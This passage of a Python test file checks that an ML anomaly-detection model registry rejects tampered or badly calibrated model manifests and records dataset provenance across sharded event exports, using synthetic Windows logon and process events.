        assert res_b.manifest["evaluation_report"]["test_distribution"]["alert_rate"] == 1.0
        assert man["evaluation_report"]["test_distribution"]["alert_rate"] == 0.0

    def test_w1a_registry_enforces_calibration_threshold_validation_and_safe_legacy(self, tmp_path):
        events, scenarios = _generate_supervised_multi_host_stream("windows")
        records = build_native_dataset("windows", events, scenarios)
        pol = QualificationPolicy(min_baseline_rows=10, min_time_span_seconds=900.0, embargo_seconds=900.0)
        res = train_native_isolation_forest(
            records,
            tmp_path / "base_if",
            IsolationForestConfig(os_name="windows", n_estimators=20),
            qualification_policy=pol,
        )
        assert res.status == "QUALIFIED"
        base_manifest = json.loads(res.manifest_path.read_text(encoding="utf-8"))

        reg = NativeModelRegistry(tmp_path / "reg_guard")

        # 1. Invalid / missing / non-finite thresholds and comparison operators must fail closed
        invalid_mutations = [
            ("missing_val", lambda m: m["threshold_policy"].pop("threshold_value")),
            ("nan_val", lambda m: m["threshold_policy"].__setitem__("threshold_value", float("nan"))),
            ("inf_val", lambda m: m["threshold_policy"].__setitem__("threshold_value", float("inf"))),
            ("bool_val", lambda m: m["threshold_policy"].__setitem__("threshold_value", True)),
            ("str_val", lambda m: m["threshold_policy"].__setitem__("threshold_value", "0.5")),
            ("bad_comp", lambda m: m["threshold_policy"].__setitem__("threshold_comparison", "==")),
            ("null_comp", lambda m: m["threshold_policy"].__setitem__("threshold_comparison", None)),
        ]
        for label, mutator in invalid_mutations:
            bad_m = json.loads(json.dumps(base_manifest))
            mutator(bad_m)
            bad_p = tmp_path / "base_if" / f"bad_{label}.json"
            # json.dumps rejects allow_nan=False unless allow_nan=True (standard Python default writes NaN/Infinity)
            bad_p.write_text(json.dumps(bad_m), encoding="utf-8")
            with pytest.raises(ArtifactIntegrityError):
                reg.load_verified_model(bad_p, expected_os="windows", min_execution_mode="shadow")

        # 2. Tampering TIE_SATURATED_REVIEW_REQUIRED to SHADOW / shadow fails in load, register, and promote
        sat_m = json.loads(json.dumps(base_manifest))
        sat_m["model_id"] = "sat_blocked"
        sat_m["threshold_calibration_status"] = "TIE_SATURATED_REVIEW_REQUIRED"
        sat_m["threshold_policy"]["threshold_calibration_status"] = "TIE_SATURATED_REVIEW_REQUIRED"
        sat_m["evaluation_report"]["threshold_calibration_status"] = "TIE_SATURATED_REVIEW_REQUIRED"
        sat_m["evaluation_report"]["calibration_diagnostics"]["threshold_calibration_status"] = "TIE_SATURATED_REVIEW_REQUIRED"
        sat_m["evaluation_report"]["calibration_diagnostics"]["calibration_qualified"] = False
        sat_m["lifecycle_state"] = "SHADOW"
        sat_m["permitted_execution_mode"] = "shadow"
        sat_tampered_p = tmp_path / "base_if" / "sat_tampered.json"
        sat_tampered_p.write_text(json.dumps(sat_m), encoding="utf-8")
        with pytest.raises(ArtifactIntegrityError, match="calibration status"):
            reg.load_verified_model(sat_tampered_p, expected_os="windows", min_execution_mode="shadow")
        with pytest.raises(ArtifactIntegrityError, match="Cannot register model with calibration status"):
            reg.register_model(sat_tampered_p)

        # Registering as EXPERIMENTAL + disabled succeeds for audit, but promote_model -> SHADOW/QUALIFIED/APPROVED fails closed
        sat_m["lifecycle_state"] = "EXPERIMENTAL"
        sat_m["permitted_execution_mode"] = "disabled"
        sat_m["validation_status"] = "NOT_QUALIFIED"
        sat_exp_p = tmp_path / "base_if" / "sat_exp.json"
        sat_exp_p.write_text(json.dumps(sat_m), encoding="utf-8")
        reg.register_model(sat_exp_p)
        with pytest.raises(ArtifactIntegrityError, match="failed calibration status"):
            reg.promote_model("sat_blocked", "1.0.0", LifecycleState.SHADOW, "owner", "bypass try", "ref://1")
        # Moving to REVIEW_REQUIRED for audit is allowed while remaining disabled, and QUALIFIED/APPROVED fails closed
        comp_sat = reg.compare_candidate_with_incumbent("sat_blocked@1.0.0")
        rev_rec = reg.promote_model("sat_blocked", "1.0.0", LifecycleState.REVIEW_REQUIRED, "reviewer", "ack", "ref://1")
        assert rev_rec["permitted_execution_mode"] == "disabled"
        with pytest.raises(ArtifactIntegrityError, match="failed calibration status"):
            reg.promote_model(
                "sat_blocked",
                "1.0.0",
                LifecycleState.QUALIFIED,
                "reviewer",
                "bypass",
                "ref://2",
                expected_current_state=LifecycleState.REVIEW_REQUIRED,
                expected_artifact_hash=sat_m["artifact_hash"],
                expected_extractor_revision=sat_m["feature_extractor_revision"],
                comparison_hash=comp_sat["comparison_hash"],
                operation_id="op-sat-qual",
            )

        # 3. Legacy pre-W1-A manifest compatibility without qualification bypass
        legacy_ok = json.loads(json.dumps(base_manifest))
        legacy_ok["model_id"] = "legacy_ok_if"
        legacy_ok.pop("threshold_calibration_status", None)
        legacy_ok["threshold_policy"].pop("threshold_calibration_status", None)
        legacy_ok["threshold_policy"].pop("threshold_comparison", None)
        legacy_ok["evaluation_report"].pop("threshold_comparison", None)
        legacy_ok["evaluation_report"].pop("threshold_calibration_status", None)
        legacy_ok["evaluation_report"].pop("calibration_diagnostics", None)
        legacy_ok_p = tmp_path / "base_if" / "legacy_ok.json"
        legacy_ok_p.write_text(json.dumps(legacy_ok), encoding="utf-8")
        loaded_legacy = reg.load_verified_model(legacy_ok_p, expected_os="windows", min_execution_mode="shadow")
        assert loaded_legacy.threshold_comparison == ">="

        # Legacy IsolationForest with high validation alert_rate (e.g., B2's 10.28%) cannot enter SHADOW, QUALIFIED, APPROVED, or executable mode
        legacy_b2 = json.loads(json.dumps(legacy_ok))
        legacy_b2["model_id"] = "legacy_b2_high_fpr"
        legacy_b2["evaluation_report"]["val_distribution"]["alert_rate"] = 0.102801
        legacy_b2["evaluation_report"]["val_distribution"].pop("alert_count", None)
        legacy_b2_shadow_p = tmp_path / "base_if" / "legacy_b2_shadow.json"
        legacy_b2_shadow_p.write_text(json.dumps(legacy_b2), encoding="utf-8")
        with pytest.raises(ArtifactIntegrityError, match="exceeds calibration budget"):
            reg.load_verified_model(legacy_b2_shadow_p, expected_os="windows", min_execution_mode="shadow")
        with pytest.raises(ArtifactIntegrityError, match="exceeds calibration budget"):
            reg.register_model(legacy_b2_shadow_p)

        # Registering legacy_b2 strictly as EXPERIMENTAL + disabled preserves audit without permitting SHADOW/QUALIFIED/APPROVED
        legacy_b2["lifecycle_state"] = "EXPERIMENTAL"
        legacy_b2["permitted_execution_mode"] = "disabled"
        legacy_b2_exp_p = tmp_path / "base_if" / "legacy_b2_exp.json"
        legacy_b2_exp_p.write_text(json.dumps(legacy_b2), encoding="utf-8")
        reg.register_model(legacy_b2_exp_p)
        with pytest.raises(ArtifactIntegrityError, match="exceeds calibration budget"):
            reg.promote_model("legacy_b2_high_fpr", "1.0.0", LifecycleState.SHADOW, "reviewer", "shadow bypass", "ref://b2")
        comp_b2 = reg.compare_candidate_with_incumbent("legacy_b2_high_fpr@1.0.0")
        b2_rev = reg.promote_model("legacy_b2_high_fpr", "1.0.0", LifecycleState.REVIEW_REQUIRED, "reviewer", "audit", "ref://b2")
        assert b2_rev["permitted_execution_mode"] == "disabled"
        with pytest.raises(ArtifactIntegrityError, match="exceeds calibration budget"):
            reg.promote_model(
                "legacy_b2_high_fpr",
                "1.0.0",
                LifecycleState.QUALIFIED,
                "reviewer",
                "promote b2",
                "ref://b2",
                expected_current_state=LifecycleState.REVIEW_REQUIRED,
                expected_artifact_hash=b2_rev["artifact_hash"],
                expected_extractor_revision=base_manifest["feature_extractor_revision"],
                comparison_hash=comp_b2["comparison_hash"],
                operation_id="op-b2-qual",
            )
        with pytest.raises(ArtifactIntegrityError, match="Disallowed lifecycle transition|exceeds calibration budget"):
            reg.promote_model(
                "legacy_b2_high_fpr",
                "1.0.0",
                LifecycleState.APPROVED,
                "reviewer",
                "approve b2",
                "ref://b2",
                expected_current_state=LifecycleState.REVIEW_REQUIRED,
                expected_artifact_hash=b2_rev["artifact_hash"],
                expected_extractor_revision=base_manifest["feature_extractor_revision"],
                comparison_hash=comp_b2["comparison_hash"],
                operation_id="op-b2-appr",
            )

        # Stripping calibration metadata from a failed-calibration manifest must NOT bypass execution restrictions
        stripped_partial = json.loads(json.dumps(sat_m))
        stripped_partial["model_id"] = "stripped_partial"
        stripped_partial["lifecycle_state"] = "SHADOW"
        stripped_partial["permitted_execution_mode"] = "shadow"
        stripped_partial.pop("threshold_calibration_status", None)
        stripped_partial["threshold_policy"].pop("threshold_calibration_status", None)
        stripped_partial["evaluation_report"]["calibration_diagnostics"] = {
            "threshold_calibration_status": "TIE_SATURATED_REVIEW_REQUIRED",
            "calibration_qualified": False,
        }
        stripped_partial_p = tmp_path / "base_if" / "stripped_partial.json"
        stripped_partial_p.write_text(json.dumps(stripped_partial), encoding="utf-8")
        with pytest.raises(ArtifactIntegrityError, match="TIE_SATURATED_REVIEW_REQUIRED|calibration"):
            reg.load_verified_model(stripped_partial_p, expected_os="windows", min_execution_mode="shadow")

        stripped_full = json.loads(json.dumps(base_manifest))
        stripped_full["model_id"] = "stripped_full"
        stripped_full.pop("threshold_calibration_status", None)
        stripped_full["threshold_policy"].pop("threshold_calibration_status", None)
        stripped_full["threshold_policy"].pop("threshold_comparison", None)
        stripped_full["evaluation_report"].pop("threshold_calibration_status", None)
        stripped_full["evaluation_report"].pop("calibration_diagnostics", None)
        stripped_full["evaluation_report"].pop("threshold_comparison", None)
        stripped_full["evaluation_report"]["val_distribution"]["alert_rate"] = 0.12
        stripped_full["evaluation_report"]["val_distribution"].pop("alert_count", None)
        stripped_full_p = tmp_path / "base_if" / "stripped_full.json"
        stripped_full_p.write_text(json.dumps(stripped_full), encoding="utf-8")
        with pytest.raises(ArtifactIntegrityError, match="exceeds calibration budget"):
            reg.load_verified_model(stripped_full_p, expected_os="windows", min_execution_mode="shadow")
        with pytest.raises(ArtifactIntegrityError, match="exceeds calibration budget"):
            reg.register_model(stripped_full_p)

        # Missing or invalid validation alert_rate / count evidence cannot qualify or execute a legacy IsolationForest
        bad_evidence_cases = [
            ("missing_eval", lambda m: m.__setitem__("evaluation_report", "not_a_dict")),
            ("missing_val_dist", lambda m: m["evaluation_report"].pop("val_distribution")),
            ("null_rate", lambda m: m["evaluation_report"]["val_distribution"].__setitem__("alert_rate", None)),
            ("nan_rate", lambda m: m["evaluation_report"]["val_distribution"].__setitem__("alert_rate", float("nan"))),
            ("zero_count", lambda m: m["evaluation_report"]["val_distribution"].__setitem__("count", 0)),
            ("inconsistent_count", lambda m: (m["evaluation_report"]["val_distribution"].__setitem__("alert_rate", 0.0), m["evaluation_report"]["val_distribution"].__setitem__("alert_count", 25))),
        ]
        for label, mut in bad_evidence_cases:
            bad_ev = json.loads(json.dumps(legacy_ok))
            bad_ev["model_id"] = f"legacy_{label}"
            mut(bad_ev)
            bad_ev_p = tmp_path / "base_if" / f"legacy_{label}.json"
            bad_ev_p.write_text(json.dumps(bad_ev), encoding="utf-8")
            with pytest.raises(ArtifactIntegrityError):
                reg.load_verified_model(bad_ev_p, expected_os="windows", min_execution_mode="shadow")

        # Legacy NOT_QUALIFIED manifest still cannot bypass into load_verified_model or promote
        legacy_nq = json.loads(json.dumps(legacy_ok))
        legacy_nq["model_id"] = "legacy_nq"
        legacy_nq["validation_status"] = "NOT_QUALIFIED"
        legacy_nq_p = tmp_path / "base_if" / "legacy_nq.json"
        legacy_nq_p.write_text(json.dumps(legacy_nq), encoding="utf-8")
        reg.register_model(legacy_nq_p)
        comp_nq = reg.compare_candidate_with_incumbent("legacy_nq@1.0.0")
        legacy_nq_rev = reg.promote_model("legacy_nq", "1.0.0", LifecycleState.REVIEW_REQUIRED, "reviewer", "audit", "ref://nq")
        assert legacy_nq_rev["permitted_execution_mode"] == "disabled"
        with pytest.raises(ArtifactIntegrityError, match="Cannot promote NOT_QUALIFIED"):
            reg.promote_model(
                "legacy_nq",
                "1.0.0",
                LifecycleState.QUALIFIED,
                "reviewer",
                "bypass",
                "ref://nq",
                expected_current_state=LifecycleState.REVIEW_REQUIRED,
                expected_artifact_hash=legacy_nq_rev["artifact_hash"],
                expected_extractor_revision=base_manifest["feature_extractor_revision"],
                comparison_hash=comp_nq["comparison_hash"],
                operation_id="op-nq-qual",
            )
        legacy_nq_prod = json.loads(json.dumps(legacy_nq))
        legacy_nq_prod["lifecycle_state"] = "APPROVED"
        legacy_nq_prod_p = tmp_path / "base_if" / "legacy_nq_prod.json"
        legacy_nq_prod_p.write_text(json.dumps(legacy_nq_prod), encoding="utf-8")
        with pytest.raises(ArtifactIntegrityError, match="Production execution requires validation_status=QUALIFIED"):
            reg.load_verified_model(legacy_nq_prod_p, expected_os="windows", min_execution_mode="production")

    def test_w1a_end_to_end_export_propagation_for_iforest_and_xgboost_and_anti_fallback(self, tmp_path):
        from ml.native_ml import (
            train_native_isolation_forest_from_export,
            train_native_xgboost_from_export,
        )
        from ml.native_ml.export_adapter import load_endpoint_exports_readonly

        events, scenarios = _generate_supervised_multi_host_stream("windows")
        # Partition chronological stream cleanly across 3 rotated shards (.2 -> .1 -> active)
        shard_2 = [e for e in events if e["timestamp"] < _iso(1_700_502_000.0)]
        shard_1 = [e for e in events if _iso(1_700_502_000.0) <= e["timestamp"] < _iso(1_700_504_500.0)]
        shard_0 = [e for e in events if e["timestamp"] >= _iso(1_700_504_500.0)]
        assert shard_2 and shard_1 and shard_0

        exp_dir = tmp_path / "e2e_multi_shard"
        primary = self._write_shard_series(
            exp_dir,
            [
                ("normalized_events.jsonl.2", shard_2),
                ("normalized_events.jsonl.1", shard_1),
                ("normalized_events.jsonl", shard_0),
            ],
        )
        sess_json = [
            {
                "session_id": s.scenario_id,
                "os_name": s.os_name,
                "host_identity": "",
                "agent_id": "",
                "activity_class": (
                    "verified_benign"
                    if s.label_category == LabelCategory.VERIFIED_BENIGN
                    else "verified_positive_controlled_attack"
                ),
                "start_timestamp_utc": _iso(s.start_epoch),
                "end_timestamp_utc": _iso(s.end_epoch),
                "expected_channels": ["Security"],
                "ground_truth_provenance": s.label_source,
                "independent_evidence_ref": f"lab://{s.scenario_id}",
            }
            for s in scenarios
        ]
        sess_path = tmp_path / "e2e_sessions.json"
        sess_path.write_text(json.dumps({"sessions": sess_json}), encoding="utf-8")

        loaded_events, meta = load_endpoint_exports_readonly(primary, expected_os="windows", source_format="jsonl")
        full_sha = meta["export_sha256"]
        active_sha = meta["active_file_sha256"]
        assert full_sha != active_sha
        assert meta["export_sha256_scope"] == "ordered_shard_series"
        assert meta["fingerprint_algorithm"] == "sha256_ordered_shard_stream_v1"

        pol = QualificationPolicy(
            min_baseline_rows=10,
            min_supervised_positives_per_split=4,
            min_supervised_benign_per_split=6,
            min_distinct_hosts_supervised=2,
            min_time_span_seconds=900.0,
            embargo_seconds=900.0,
        )

        # 1. End-to-end IsolationForest export -> qualification -> manifest provenance propagation
        if_res = train_native_isolation_forest_from_export(
            primary,
            output_dir=tmp_path / "e2e_if_out",
            config=IsolationForestConfig(os_name="windows", n_estimators=20),
            sessions_json_path=sess_path,
            qualification_policy=pol,
        )
        assert if_res.status == "QUALIFIED"
        for src in (if_res.manifest, if_res.manifest["qualification_report"]):
            assert (src.get("dataset_sha256") or src.get("data_sha256")) == full_sha
        assert if_res.manifest["dataset_sha256_scope"] == "ordered_shard_series"
        assert if_res.manifest["dataset_fingerprint_algorithm"] == "sha256_ordered_shard_stream_v1"
        assert if_res.manifest["active_file_sha256"] == active_sha
        assert if_res.manifest["dataset_shard_count"] == 3

        # 2. End-to-end XGBoost export -> qualification -> manifest provenance propagation
        xgb_res = train_native_xgboost_from_export(
            primary,
            output_dir=tmp_path / "e2e_xgb_out",
            config=NativeXGBoostConfig(os_name="windows", n_estimators=20, max_depth=3),
            sessions_json_path=sess_path,
            qualification_policy=pol,
        )
        assert xgb_res.status == "QUALIFIED"
        assert xgb_res.manifest["dataset_sha256"] == full_sha
        assert xgb_res.manifest["qualification_report"]["data_sha256"] == full_sha
        assert xgb_res.manifest["dataset_sha256_scope"] == "ordered_shard_series"
        assert xgb_res.manifest["dataset_fingerprint_algorithm"] == "sha256_ordered_shard_stream_v1"
        assert xgb_res.manifest["active_file_sha256"] == active_sha
        assert xgb_res.manifest["dataset_shard_count"] == 3

        # 3. Anti-fallback enforcement: active-file-only sha or scope='single_file' on multi-shard export must fail closed
        recs = build_native_dataset("windows", loaded_events, scenarios)
        with pytest.raises(ValueError, match="active_file_sha256 fallback"):
            train_native_isolation_forest(
                recs,
                tmp_path / "reject_if_active",
                IsolationForestConfig(os_name="windows", n_estimators=10),
                qualification_policy=pol,
                dataset_sha256=active_sha,
                export_metadata=meta,
            )
        with pytest.raises(ValueError, match="active_file_sha256 fallback"):
            train_native_xgboost(
                recs,
                tmp_path / "reject_xgb_active",
                NativeXGBoostConfig(os_name="windows", n_estimators=10, max_depth=3),
                qualification_policy=pol,
                dataset_sha256=active_sha,
                export_metadata=meta,
            )

        bad_meta = dict(meta)
        bad_meta["export_sha256"] = active_sha
        with pytest.raises(ValueError, match="Refusing active-file-only"):
            train_native_isolation_forest(
                recs,
                tmp_path / "reject_bad_meta",
                IsolationForestConfig(os_name="windows", n_estimators=10),
                qualification_policy=pol,
                export_metadata=bad_meta,
            )
        bad_scope_meta = dict(meta)
        bad_scope_meta["export_sha256_scope"] = "single_file"
        with pytest.raises(ValueError, match="ordered_shard_series"):
            train_native_xgboost(
                recs,
                tmp_path / "reject_bad_scope",
                NativeXGBoostConfig(os_name="windows", n_estimators=10, max_depth=3),
                qualification_policy=pol,
                export_metadata=bad_scope_meta,
            )

        # 4. Missing shard triggers fail-closed NOT_QUALIFIED with no model emitted
        miss_dir = tmp_path / "e2e_missing_shard"
        miss_primary = self._write_shard_series(
            miss_dir,
            [
                ("normalized_events.jsonl.2", shard_2),
                ("normalized_events.jsonl.1", shard_1),
                ("normalized_events.jsonl", shard_0),
            ],
        )
        (miss_dir / "normalized_events.jsonl.1").unlink()
        fail_res = train_native_isolation_forest_from_export(
            miss_primary,
            output_dir=tmp_path / "e2e_fail_out",
            config=IsolationForestConfig(os_name="windows", n_estimators=10),
            sessions_json_path=sess_path,
            qualification_policy=pol,
        )
        assert fail_res.status == "NOT_QUALIFIED"
        assert fail_res.model_path is None

    def test_w1d1_extractor_revision_binding_and_registry_compatibility(self, tmp_path):
        from ml.native_ml.features import DEFAULT_WINDOWS_NATIVE_EXTRACTOR_REVISION

        t0 = 1_701_200_000.0
        evs = [_win_event("ext_w0", t0 - 950.0, 4624, user="alice")]
        scenarios = [
            NativeScenarioLabel(
                scenario_id=f"sc_ext_{block}",
                os_name="windows",
                start_epoch=(t0 - 960.0) if block == 0 else (t0 + block * 1400.0 - 1.0),
                end_epoch=t0 + block * 1400.0 + 450.0,
                label_category=LabelCategory.VERIFIED_BENIGN,
                label_source="controlled_baseline",
                telemetry_origin="authorized_controlled_test",
            )
            for block in range(3)
        ]
        counts_per_block = (80, 40, 20)
        for block, n_in_block in enumerate(counts_per_block):
            b_base = t0 + block * 1400.0
            for i in range(n_in_block):
                if i % 3 == 0:
                    evs.append(
                        _win_event(
                            f"ext_{block}_{i}",
                            b_base + i * 4.0,
                            4624 if (i % 6) else 4625,
                            ip=f"198.51.100.{(i % 7) + 1}",
                            user=f"u_{i % 5}",
                        )
                    )
                else:
                    evs.append(
                        _win_event(
                            f"ext_{block}_{i}",
                            b_base + i * 4.0,
                            1,
                            channel="Microsoft-Windows-Sysmon/Operational",
                            ip=None,
                            proc=rf"C:\Tools\app_{i % 7}.exe",
                            cmd=f"app_{i % 7}.exe --run",
                        )
                    )
        # Disjoint attack event in test tail so baseline evaluation succeeds
        evs.append(
            _win_event(
                "ext_atk_0",
                t0 + 4200.0,
                4625,
                ip="203.0.113.5",
                user="alice",
            )
        )
        scenarios.append(
            NativeScenarioLabel(
                scenario_id="sc_ext_attack",
                os_name="windows",
                start_epoch=t0 + 4199.0,
                end_epoch=t0 + 4201.0,
                label_category=LabelCategory.VERIFIED_POSITIVE,
                label_source="controlled_red_team_test",
                telemetry_origin="authorized_controlled_test",
            )
        )
        recs = build_native_dataset("windows", evs, scenarios)
        pol = QualificationPolicy(min_baseline_rows=10, min_time_span_seconds=900.0, embargo_seconds=300.0)
        res = train_native_isolation_forest(
            recs,
            tmp_path / "ext_rev_if",
            IsolationForestConfig(os_name="windows", n_estimators=20),
            qualification_policy=pol,
        )
        assert res.status == "QUALIFIED", res.qualification_report.deficiencies
        assert res.manifest["feature_extractor_revision"] == DEFAULT_WINDOWS_NATIVE_EXTRACTOR_REVISION
        assert res.manifest_path is not None

        reg = NativeModelRegistry(tmp_path / "ext_rev_reg")
        loaded_ok = reg.load_verified_model(
            res.manifest_path, expected_os="windows", require_compatible_extractor=True
        )
        assert loaded_ok.feature_extractor_revision == DEFAULT_WINDOWS_NATIVE_EXTRACTOR_REVISION

        # Legacy manifest omitting feature_extractor_revision still loads in default mode, blocked when strict=True
        man_legacy = json.loads(res.manifest_path.read_text(encoding="utf-8"))
        man_legacy.pop("feature_extractor_revision", None)
        res.manifest_path.write_text(json.dumps(man_legacy, indent=2), encoding="utf-8")
        assert reg.load_verified_model(res.manifest_path, expected_os="windows").feature_extractor_revision is None
        with pytest.raises(ArtifactIntegrityError, match="Incompatible feature_extractor_revision"):
            reg.load_verified_model(
                res.manifest_path, expected_os="windows", require_compatible_extractor=True
            )

        # Mismatched 64-hex revision fails strict check
        man_bad = json.loads(res.manifest_path.read_text(encoding="utf-8"))
        man_bad["feature_extractor_revision"] = "a" * 64
        res.manifest_path.write_text(json.dumps(man_bad, indent=2), encoding="utf-8")
        with pytest.raises(ArtifactIntegrityError, match="Incompatible feature_extractor_revision"):
            reg.load_verified_model(
                res.manifest_path, expected_os="windows", require_compatible_extractor=True
            )
